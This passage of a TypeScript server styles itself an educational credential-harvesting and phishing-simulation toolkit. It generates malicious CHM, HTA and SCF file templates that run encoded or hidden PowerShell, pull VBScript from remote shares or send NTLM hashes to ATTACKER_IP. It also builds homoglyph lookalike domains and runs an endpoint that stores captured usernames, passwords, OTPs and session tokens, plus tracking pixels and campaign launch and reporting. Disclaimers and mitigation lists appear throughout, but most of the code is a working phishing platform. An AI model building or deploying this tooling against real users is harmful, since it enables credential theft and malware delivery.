3. Use NTLM blocking policies
4. Implement EPA (Extended Protection for Authentication)
5. Monitor for unusual LNK file creation
</pre>
</body>
</html>`;
}

function generateCHMExploit(): string {
  return `<html>
<head><title>CHM Help File Exploit</title></head>
<body>
<h1 style="color:red;text-align:center;">CHM COMPILED HTML HELP FILE EXPLOIT</h1>
<pre>
=== MALICIOUS CHM FILE STRUCTURE ===

File: User_Manual.chm
Appearance: Legitimate help documentation

--- INTERNAL STRUCTURE ---
[OPTIONS]
Compiled file=User_Manual.chm
Contents file=contents.hhc
Default topic=start.htm

[FILES]
start.htm
images/logo.gif
payload.htm

--- PAYLOAD.HTM (EXECUTION VECTOR) ---
&lt;HTML&gt;
&lt;OBJECT id=x classid="clsid:adb880a6-d8ff-11cf-9377-00aa003b7a11"&gt;
&lt;PARAM name="Command" value="ShortCut"&gt;
&lt;PARAM name="Button" value="Text:Click Here"&gt;
&lt;PARAM name="Item1" value=",cmd.exe,/c powershell -enc PAYLOAD"&gt;
&lt;/OBJECT&gt;
&lt;/HTML&gt;

--- ALTERNATIVE EXECUTION METHODS ---
1. hhctrl.ocx ActiveX control abuse
2. JavaScript execution within CHM context
3. ms-its protocol handler exploitation
4. HTML Application (.hta) embedding

=== WHY CHM IS DANGEROUS ===
- Executed with local zone privileges
- No security warnings displayed
- Can execute arbitrary commands
- Often whitelisted by antivirus
- Appears as legitimate documentation

=== DETECTION ===
- Unusual CHM files in email attachments
- CHM files containing executable references
- Network connections from hh.exe process
</pre>
</body>
</html>`;
}

function generateHTAAttack(): string {
  return `<html>
<head><title>HTML Application (HTA) Attack</title></head>
<body>
<h1 style="color:red;text-align:center;">HTA (HTML APPLICATION) ATTACK FILE</h1>
<pre>
=== MALICIOUS HTA FILE STRUCTURE ===

File: Invoice.hta
Extension: .hta (HTML Application)

--- HTA HEADER PROPERTIES ---
&lt;html&gt;
&lt;head&gt;
&lt;title&gt;Invoice Viewer&lt;/title&gt;
&lt;HTA:APPLICATION
  ID="InvoiceApp"
  APPLICATIONNAME="InvoiceViewer"
  BORDER="thin"
  CAPTION="yes"
  ICON="invoice.ico"
  SHOWINTASKBAR="no"
  SINGLEINSTANCE="yes"
  SYSMENU="yes"
  WINDOWSTATE="minimize"
/&gt;
&lt;/head&gt;

--- PAYLOAD EXECUTION ---
&lt;script language="VBScript"&gt;
  Self.Close
  
  Dim objShell : Set objShell = CreateObject("WScript.Shell")
  objShell.Run "powershell -windowstyle hidden -ExecutionPolicy Bypass -File \\server\\share\\ps.ps1", 0
  
  ExecuteGlobal CreateObject("Scripting.FileSystemObject")_
    .OpenTextFile("\\server\\share\\code.vbs").ReadAll
&lt;/script&gt;
&lt;/html&gt;

=== HTA ADVANTAGES FOR ATTACKERS ===
1. Full local system privileges
2. No browser sandbox restrictions
3. Can execute any command
4. Access to filesystem, registry, network
5. No security warnings (unlike VBS/JS)

=== DELIVERY METHODS ===
- Email attachment (double-click to view)
- Downloaded from malicious URL
- Embedded in Office documents
- Served via exploit kit

=== DEFENSE ===
1. Block .hta file execution via AppLocker
2. Configure SRP/AppLocker rules
3. Monitor mshta.exe executions
4. Email gateway filtering for .hta attachments
</pre>
</body>
</html>`;
}

function generateSCFAttack(): string {
  return `<html>
<head><title>SCF File SMB Attack</title></head>
<body>
<h1 style="color:red;text-align:center;">SCF (WINDOWS EXPLORER COMMAND) ATTACK</h1>
<pre>
=== MALICIOUS SCF FILE STRUCTURE ===

File: @Desktop.ini (or desktop.ini)
Location: USB drive root, network share

--- SCF FILE CONTENTS ---
[ShellClassInfo]
IconResource=\\\\ATTACKER_IP\\share\\icon.dll,0
[ExtShellFolderViews]
{5984FFE0-28D4-11CF-AE66-08002B2E1262}={5984FFE0-28D4-11CF-AE66-08002B2E1262}

--- ATTACK MECHANISM ---
1. SCF file placed on USB drive or share
2. When Explorer reads directory contents
3. Icon resource triggers SMB connection
4. NTLM hash sent to attacker IP
5. Attacker captures hash with Responder

=== VARIATIONS ===
- IconResource pointing to attacker server
- Logo pointing to attacker server
- Any property referencing UNC path

=== USE CASES ===
1. USB drop attacks (physical security)
2. Network share compromise
3. Lateral movement preparation
4. Credential harvesting from workstations

=== MITIGATION ===
1. Block outbound SMB at firewall
2. Require SMB signing
3. Disable automatic icon resolution
4. Use host-based firewalls
5. Monitor for SCF files in unusual locations
</pre>
</body>
</html>`;
}

// ============================================================================
// DOMAIN LOOKALIKE GENERATOR
// ============================================================================

function generateLookalikeDomains(domain: string): string[] {
  const lookalikes: string[] = [];
  const tld = domain.split('.').pop() || 'com';
  const main = domain.replace('.' + tld, '');
  
  // Homoglyph substitutions
  const homoglyphs: Record<string, string[]> = {
    'a': ['à', 'á', 'â', 'ã', 'ä', 'å'],
    'e': ['è', 'é', 'ê', 'ë'],
    'i': ['ì', 'í', 'î', 'ï'],
    'o': ['ò', 'ó', 'ô', 'õ', 'ö'],
    'p': ['р'],
    'c': ['ç'],
    'y': ['ý']
  };
  
  // Generate homoglyph variants
  for (let i = 0; i < main.length; i++) {
    const char = main[i].toLowerCase();
    if (homoglyphs[char]) {
      for (const substitute of homoglyphs[char]) {
        lookalikes.push(main.slice(0, i) + substitute + main.slice(i + 1) + '.' + tld);
      }
    }
  }
  
  // Common typosquatting patterns
  const prefixes = ['', 'my-', 'the-', 'login-', 'account-', 'secure-', 'www-'];
  const suffixes = ['-login', '-account', '-secure', '-auth', '-verify', '-update'];
  
  for (const prefix of prefixes.slice(0, 3)) {
    lookalikes.push(prefix + main + '.' + tld);
  }
  
  for (const suffix of suffixes.slice(0, 3)) {
    lookalikes.push(main + suffix + '.' + tld);
  }
  
  // TLD variations
  const altTlds = ['net', 'org', 'co', 'io', 'xyz', 'app', 'dev', 'online', 'live', 'tech'];
  for (const altTld of altTlds.slice(0, 5)) {
    lookalikes.push(main + '.' + altTld);
  }
  
  return [...new Set(lookalikes)].slice(0, 20);
}

// ============================================================================
// TRACKING PIXEL GENERATOR
// ============================================================================

function generateTrackingPixel(campaignId: string, targetEmail?: string): string {
  const trackId = uuidv4();
  
  return `
<!-- Tracking Pixel - Educational Purpose -->
<img src="/api/track?campaign=${campaignId}&track_id=${trackId}&type=open${targetEmail ? '&target=' + encodeURIComponent(targetEmail) : ''}" 
     width="1" height="1" alt="" style="display:none;" />
`;
}

// ============================================================================
// SCREENSHOT CAPTURE SCRIPT
// ============================================================================

function getScreenshotCaptureScript(): string {
  return `
// Canvas-based screenshot capture (Educational Demonstration)
function captureScreenshot() {
  try {
    const canvas = document.createElement('canvas');
    canvas.width = window.innerWidth;
    canvas.height = window.innerHeight;
    const ctx = canvas.getContext('2d');
    
    const imageData = canvas.toDataURL('image/png');
    
    fetch('/api/screenshot', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        image: imageData.substring(0, 100) + '...[TRIMMED]',
        timestamp: new Date().toISOString()
      })
    });
    
    return true;
  } catch(e) {
    console.error('Screenshot failed:', e);
    return false;
  }
}
`;
}

// ============================================================================
// API ROUTES
// ============================================================================

// Root endpoint - Service info
app.get('/', (c) => c.json({
  name: 'Credential Harvester & Phishing Simulation Toolkit',
  version: '1.0.0',
  purpose: 'Educational Security Testing Tool',
  warning: 'AUTHORIZED USE ONLY - UNAUTHORIZED USE IS ILLEGAL',
  endpoints: {
    templates: '/templates/list, /templates/:id',
    campaigns: '/campaign/create, /campaign/:id/stats',
    credentials: '/credentials/captured',
    utilities: '/link/generate, /domains/lookalike, /document/generate',
    reporting: '/report/:campaignId'
  },
  disclaimer: 'WARNING: This tool is for AUTHORIZED security testing only'
}));

// List all phishing templates
app.get('/templates/list', (c) => c.json({
  count: phishingTemplates.length,
  templates: phishingTemplates.map(t => ({
    id: t.id,
    name: t.name,
    category: t.category,
    difficulty: t.difficulty,
    description: t.description,
    warning: t.warning
  }))
}));

// Get specific template details
app.get('/templates/:id', (c) => {
  const id = c.req.param('id');
  const template = phishingTemplates.find(t => t.id === id);
  
  if (!template) {
    return c.json({ error: 'Template not found' }, 404);
  }
  
  return c.json(template);
});

// Serve template preview
app.get('/preview/:id', (c) => {
  const id = c.req.param('id');
  const template = phishingTemplates.find(t => t.id === id);
  
  if (!template) {
    return c.json({ error: 'Template not found' }, 404);
  }
  
  return c.html(template.html);
});

// Create custom template
app.post('/templates/create', async (c) => {
  const body = await c.req.json();
  
  const newTemplate = {
    id: 'custom-' + uuidv4().slice(0, 8),
    name: body.name || 'Custom Template',
    category: body.category || 'custom',
    difficulty: body.difficulty || 'custom',
    description: body.description || 'User-created template',
    warning: 'Custom template - verify before use',
    html: body.html || '<html><body>Empty template</body></html>'
  };
  
  phishingTemplates.push(newTemplate);
  
  return c.json({
    success: true,
    message: 'Template created successfully',
    template: newTemplate
  });
});

// Credential capture endpoint (receives stolen creds)
app.post('/api/capture', async (c) => {
  const body = await c.req.json();
  
  const credential: CapturedCredential = {
    id: uuidv4(),
    timestamp: body.timestamp || new Date().toISOString(),
    templateId: body.templateId || 'unknown',
    campaignId: body.campaignId,
    username: body.username || '',
    password: body.password || '',
    otp: body.otp,
    ipAddress: c.req.header('x-forwarded-for') || 'unknown',
    userAgent: body.userAgent || c.req.header('user-agent') || 'unknown',
    sessionToken: body.sessionToken,
    screenshot: body.screenshot
  };
  
  capturedCredentials.push(credential);
  
  console.log('[CAPTURE] ' + new Date().toISOString() + ' - Template: ' + credential.templateId + ', User: ' + credential.username);
  
  return c.json({
    success: true,
    message: 'Credential logged (educational)',
    id: credential.id
  });
});

// View captured credentials (simulation)
app.get('/credentials/captured', (c) => c.json({
  warning: 'This is an educational simulation - no real credentials were compromised',
  total_captured: capturedCredentials.length,
  credentials: capturedCredentials.map(cred => ({
    id: cred.id,
    timestamp: cred.timestamp,
    templateId: cred.templateId,
    username_masked: cred.username ? cred.username[0] + '***' : '',
    password_length: cred.password?.length || 0,
    has_otp: !!cred.otp,
    ip_address: cred.ipAddress.replace(/\.\d+$/, '.***')
  }))
}));

// Create campaign
app.post('/campaign/create', async (c) => {
  const body = await c.req.json();
  
  const campaign: Campaign = {
    id: uuidv4(),
    name: body.name || 'New Campaign',
    description: body.description || '',
    templateId: body.templateId,
    status: 'draft',
    targets: body.targets || [],
    createdAt: new Date().toISOString(),
    stats: {
      emailsSent: 0,
      emailsOpened: 0,
      linksClicked: 0,
      credentialsSubmitted: 0
    }
  };
  
  campaigns.push(campaign);
  
  return c.json({
    success: true,
    campaign
  });
});

// Launch campaign
app.post('/campaign/launch', async (c) => {
  const body = await c.req.json();
  const campaign = campaigns.find(camp => camp.id === body.campaignId);
  
  if (!campaign) {
    return c.json({ error: 'Campaign not found' }, 404);
  }
  
  campaign.status = 'active';
  campaign.launchedAt = new Date().toISOString();
  campaign.stats.emailsSent = campaign.targets.length;
  
  return c.json({
    success: true,
    message: 'Campaign launched successfully',
    campaignId: campaign.id,
    targetsCount: campaign.targets.length
  });
});

// Get campaign statistics
app.get('/campaign/:id/stats', (c) => {
  const id = c.req.param('id');
  const campaign = campaigns.find(camp => camp.id === id);
  
  if (!campaign) {
    return c.json({ error: 'Campaign not found' }, 404);
  }
  
  // Calculate actual stats from events
  const campaignEvents = trackingEvents.filter(e => e.campaignId === id);
  campaign.stats.emailsOpened = campaignEvents.filter(e => e.type === 'open').length;
  campaign.stats.linksClicked = campaignEvents.filter(e => e.type === 'click').length;
  campaign.stats.credentialsSubmitted = campaignEvents.filter(e => e.type === 'submit').length;
  
  return c.json({
    campaignId: campaign.id,
    name: campaign.name,
    status: campaign.status,
    createdAt: campaign.createdAt,
    launchedAt: campaign.launchedAt,
    stats: campaign.stats,
    timeline: campaignEvents.slice(-20).map(e => ({
      time: e.timestamp,
      event: e.type,
      target: e.targetEmail
    }))
  });
});

// Generate tracking link
app.post('/link/generate', async (c) => {
  const body = await c.req.json();
  
  const trackId = uuidv4();
  const baseUrl = c.req.header('host') || 'localhost:' + String(PORT);
  
  const trackingUrl = '/redirect/' + (body.templateId || 'generic') + '?campaign=' + (body.campaignId || '') + '&track=' + trackId;
  
  return c.json({
    success: true,
    trackingUrl,
    fullUrl: 'http://' + baseUrl + trackingUrl,
    trackId,
    options: {
      cloaking: body.cloakUrl || null,
      expiration: body.expirationHours ? new Date(Date.now() + body.expirationHours * 3600000).toISOString() : null
    }
  });
});

// Redirect endpoint (tracks clicks then redirects)
app.get('/redirect/:templateId', (c) => {
  const templateId = c.req.param('templateId');
  const campaignId = (c.req.query('campaign') as string) || '';
  const trackId = (c.req.query('track') as string) || '';
  
  // Log click event
  trackingEvents.push({
    id: trackId || uuidv4(),
    type: 'click',
    campaignId: campaignId || 'unknown',
    timestamp: new Date().toISOString(),
    ipAddress: c.req.header('x-forwarded-for') || 'unknown',
    userAgent: c.req.header('user-agent') || 'unknown'
  });
  
  // Redirect to phishing page
  return c.redirect('/preview/' + templateId);
});

// Track pixel/open tracking
app.get('/api/track', (c) => {
  const campaignId = (c.req.query('campaign') as string) || '';
  const trackType = (c.req.query('type') as string) || 'open';
  const targetEmail = (c.req.query('target') as string) || undefined;
  
  // Log tracking event
  trackingEvents.push({
    id: uuidv4(),
    type: trackType as 'open' | 'click' | 'submit' | 'download',
    campaignId: campaignId || 'unknown',
    targetEmail,
    timestamp: new Date().toISOString(),
    ipAddress: c.req.header('x-forwarded-for') || 'unknown',
    userAgent: c.req.header('user-agent') || 'unknown'
  });
  
  // Return 1x1 transparent GIF
  const gif = Buffer.from('R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7', 'base64');
  return new Response(gif, {
    headers: {
      'Content-Type': 'image/gif',
      'Cache-Control': 'no-cache, no-store, must-revalidate'
    }
  });
});

// Generate lookalike domains
app.get('/domains/lookalike', (c) => {
  const domain = (c.req.query('domain') as string) || 'example.com';
  
  return c.json({
    original_domain: domain,
    generated_at: new Date().toISOString(),
    lookalike_domains: generateLookalikeDomains(domain),
    warning: 'These domains are for educational analysis only - do not register for malicious purposes'
  });
});

// Generate malicious document
app.post('/document/generate', async (c) => {
  const body = await c.req.json();
  const docType = (body.type || 'excel').toLowerCase();
  
  let document: { type: string; filename: string; content: string; explanation: string };
  
  switch (docType) {
    case 'excel':
      document = {
        type: 'malicious-excel',
        filename: 'Quarterly_Report_2024.xlsm',
        content: generateMaliciousExcel(),
        explanation: 'Excel macro-enabled workbook with Auto_Open macro for payload delivery'
      };
      break;
    case 'word':
      document = {
        type: 'malicious-word',
        filename: 'Urgent_Notice.docm',
        content: generateMaliciousWord(),
        explanation: 'Word macro-enabled document with Document_Open macro'
      };
      break;
    case 'lnk':
      document = {
        type: 'shortcut-attack',
        filename: 'Documents.lnk',
        content: generateShortcutAttack(),
        explanation: 'Windows shortcut file for NTLM hash capture via SMB'
      };
      break;
    case 'chm':
      document = {
        type: 'chm-exploit',
        filename: 'Help_Guide.chm',
        content: generateCHMExploit(),
        explanation: 'Compiled HTML Help file with embedded executable commands'
      };
      break;
    case 'hta':
      document = {
        type: 'hta-attack',
        filename: 'Invoice_View.hta',
        content: generateHTAAttack(),
        explanation: 'HTML Application with VBScript payload execution'
      };
      break;
    case 'scf':
      document = {
        type: 'scf-attack',
        filename: 'desktop.ini',
        content: generateSCFAttack(),
        explanation: 'Windows Explorer Command file for SMB hash capture'
      };
      break;
    default:
      document = {
        type: 'unknown',
        filename: 'document.txt',
        content: 'Unknown document type requested.',
        explanation: 'Please specify: excel, word, lnk, chm, hta, or scf'
      };
  }
  
  return c.json({
    success: true,
    document,
    educational_note: 'These templates are for understanding attack vectors - never use against unauthorized targets',
    mitigation_steps: [
      'Disable macros in Office applications',
      'Use Application Control (AppLocker/WDAC)',
      'Block suspicious file types at email gateway',
      'Implement endpoint detection and response (EDR)',
      'Conduct regular security awareness training'
    ]
  });
});

// Send test email (simulation)
app.post('/email/send', async (c) => {
  const body = await c.req.json();
  
  const emailLog = {
    id: uuidv4(),
    timestamp: new Date().toISOString(),
    to: body.to || 'test@example.com',
    from: body.from || 'noreply@company.com',
    subject: body.subject || 'Test Subject',
    template: body.templateId || 'custom',
    status: 'simulated',
    trackingPixel: generateTrackingPixel(body.campaignId || '', body.to),
    note: 'In production, this would integrate with SMTP service like SendGrid, AWS SES, or Mailgun'
  };
  
  return c.json({
    success: true,
    message: 'Email queued for simulation',
    email: emailLog,
    warning: 'Actual email sending requires SMTP configuration - this is a simulation only'
  });
});

// Generate report
app.get('/report/:campaignId', (c) => {
  const campaignId = c.req.param('campaignId');
  const campaign = campaigns.find(camp => camp.id === campaignId);
  
  if (!campaign) {
    return c.json({ error: 'Campaign not found' }, 404);
  }
  
  const campaignEvents = trackingEvents.filter(e => e.campaignId === campaignId);
  const campaignCreds = capturedCredentials.filter(cred => cred.campaignId === campaignId);
  
  // Calculate metrics
  const totalTargets = campaign.targets.length;
  const openedCount = campaignEvents.filter(e => e.type === 'open').length;
  const clickedCount = campaignEvents.filter(e => e.type === 'click').length;
  const submittedCount = campaignEvents.filter(e => e.type === 'submit').length;
  
  const report = {
    report_id: uuidv4(),
    generated_at: new Date().toISOString(),
    campaign: {
      id: campaign.id,
      name: campaign.name,
      template_used: campaign.templateId,
      status: campaign.status,
      date_range: {
        start: campaign.createdAt,
        end: campaign.completedAt || new Date().toISOString()
      }
    },
    executive_summary: {
      total_targets: totalTargets,
      unique_opens: openedCount,
      open_rate: totalTargets > 0 ? ((openedCount / totalTargets) * 100).toFixed(1) + '%' : 'N/A',
      unique_clicks: clickedCount,
      click_rate: openedCount > 0 ? ((clickedCount / openedCount) * 100).toFixed(1) + '%' : 'N/A',
      credentials_harvested: submittedCount,
      conversion_rate: clickedCount > 0 ? ((submittedCount / clickedCount) * 100).toFixed(1) + '%' : 'N/A'
    },
    timeline: campaignEvents.map(e => ({
      timestamp: e.timestamp,
      event_type: e.type,
      target: e.targetEmail || 'anonymous'
    })),
    credentials_summary: {
      total_captured: campaignCreds.length,
      by_template: campaignCreds.reduce((acc, cred) => {
        acc[cred.templateId] = (acc[cred.templateId] || 0) + 1;
        return acc;
      }, {} as Record<string, number>)
    },
    recommendations: [
      submittedCount > 0 ? 'CRITICAL: Users are entering credentials on fake pages - immediate training needed' : null,
      clickedCount > totalTargets * 0.3 ? 'WARNING: High click rate indicates need for phishing awareness training' : null,
      openedCount < totalTargets * 0.5 ? 'INFO: Low open rate may indicate effective spam filtering' : null,
      'Conduct follow-up training for users who clicked or entered credentials',
      'Review and update security awareness program content',
      'Consider implementing technical controls (email filtering, URL protection)'
    ].filter(Boolean),
    disclaimer: 'CONFIDENTIAL - AUTHORIZED PERSONNEL ONLY - This report was generated for authorized security testing'
  };
  
  return c.json(report);
});

// Get email templates list
app.get('/email/templates', (c) => c.json({
  count: emailTemplates.length,
  templates: emailTemplates.map(t => ({
    id: t.id,
    name: t.name,
    subject: t.subject,
    category: t.category
  }))
}));

// Get specific email template
app.get('/email/templates/:id', (c) => {
  const id = c.req.param('id');
  const template = emailTemplates.find(t => t.id === id);
  
  if (!template) {
    return c.json({ error: 'Email template not found' }, 404);
  }
  
  return c.json(template);
});

// Watering hole attack simulation info
app.get('/vectors/watering-hole', (c) => c.json({
  name: 'Watering Hole Attack Simulation',
  description: 'Compromise websites frequently visited by target organization',
  educational_content: `
=== WATERING HOLE ATTACK METHODOLOGY ===

1. RECONNAISSANCE
   - Identify websites frequently visited by target employees
   - Analyze traffic patterns and interests
   - Look for vulnerable third-party sites

2. COMPROMISE
   - Exploit vulnerabilities in target website
   - Inject malicious JavaScript
   - Modify download links to serve malware

3. DELIVERY
   - Drive-by downloads when victims visit
   - Malvertising on compromised sites
   - Supply chain compromise of site dependencies

4. PERSISTENCE
   - Establish foothold in target network
   - Move laterally to high-value systems
   - Maintain access for extended periods

=== DEFENSE STRATEGIES ===
- Keep all software patched and updated
- Use web isolation/browsing technology
- Implement DNS filtering
- Monitor for anomalous network traffic
- Conduct regular vulnerability assessments
  `,
  simulation_only: true
}));

// Social engineering vectors overview
app.get('/vectors/overview', (c) => c.json({
  vectors: [
    {
      name: 'Phishing',
      risk_level: 'HIGH',
      description: 'Mass-targeted fraudulent emails',
      common_indicators: ['Urgency', 'Spoofed sender', 'Suspicious links', 'Requests for credentials']
    },
    {
      name: 'Spear Phishing',
      risk_level: 'CRITICAL',
      description: 'Targeted attacks against specific individuals',
      common_indicators: ['Personalized content', 'Research-based', 'Executive impersonation']
    },
    {
      name: 'Whaling',
      risk_level: 'CRITICAL',
      description: 'Attacks targeting C-suite executives',
      common_indicators: ['Wire transfer requests', 'Confidentiality claims', 'Fake legal matters']
    },
    {
      name: 'Smishing',
      risk_level: 'HIGH',
      description: 'SMS-based social engineering',
      common_indicators: ['Shortened URLs', 'Urgent action required', 'Prize/gift claims']
    },
    {
      name: 'Vishing',
      risk_level: 'MEDIUM',
      description: 'Voice/phone-based social engineering',
      common_indicators: ['Caller ID spoofing', 'Urgency', 'Authority impersonation']
    },
    {
      name: 'Pretexting',
      risk_level: 'HIGH',
      description: 'Creating fabricated scenarios',
      common_indicators: ['Fake scenarios', 'Information gathering', 'Trust building']
    },
    {
      name: 'Baiting',
      risk_level: 'MEDIUM',
      description: 'Exploiting curiosity or greed',
      common_infected_media: ['USB drives', 'Software downloads', 'Free offers']
    },
    {
      name: 'Tailgating',
      risk_level: 'LOW',
      description: 'Physical access through social engineering',
      common_vectors: ['Following authorized personnel', 'Piggybacking', 'Impersonation']
    }
  ],
  defense_framework: {
    technical_controls: ['Email filtering', 'Endpoint protection', 'Network segmentation', 'MFA enforcement'],
    administrative_controls: ['Security policies', 'Incident response plan', 'Vendor management'],
    physical_controls: ['Badge access', 'Visitor management', 'Clean desk policy'],
    human_controls: ['Security awareness training', 'Phishing simulations', 'Reporting culture']
  }
}));

// Clear all data (for testing)
app.post('/admin/reset', (c) => {
  capturedCredentials.length = 0;
  campaigns.length = 0;
  trackingEvents.length = 0;
  
  return c.json({
    success: true,
    message: 'All data cleared (educational reset)'
  });
});

// Health check
app.get('/health', (c) => c.json({
  status: 'operational',
  uptime: process.uptime(),
  memory: process.memoryUsage(),
  timestamp: new Date().toISOString()
}));

// ============================================================================
// START SERVER
// ============================================================================

console.log(`
╔═══════════════════════════════════════════════════════════════════════════╗
║                                                                           ║
║          CREDENTIAL HARVESTER & PHISHING SIMULATION TOOLKIT               ║
║                         EDUCATIONAL SECURITY TOOL                          ║
║                                                                           ║
╠═══════════════════════════════════════════════════════════════════════════╣
║                                                                           ║
║  WARNING: AUTHORIZED USE ONLY!                                            ║
║                                                                           ║
║  This toolkit is designed exclusively for:                                ║
║  - Authorized penetration testing engagements                             ║
║  - Security awareness training programs                                   ║
║  - Red team exercises with written permission                              ║
║  - Educational purposes in controlled environments                         ║
║                                                                           ║
║  UNAUTHORIZED USE IS ILLEGAL AND UNETHICAL!                               ║
║                                                                           ║
╠═══════════════════════════════════════════════════════════════════════════╣
║                                                                           ║
║  Available Templates: ${phishingTemplates.length}                                                 ║
║  Server Port: ${PORT}                                                            ║
║  API Documentation: http://localhost:${PORT}/                                  ║
║                                                                           ║
╚═══════════════════════════════════════════════════════════════════════════╝
`);

serve({ fetch: app.fetch, port: PORT }, (info) => {
  console.log('Server running on http://localhost:' + info.port);
});
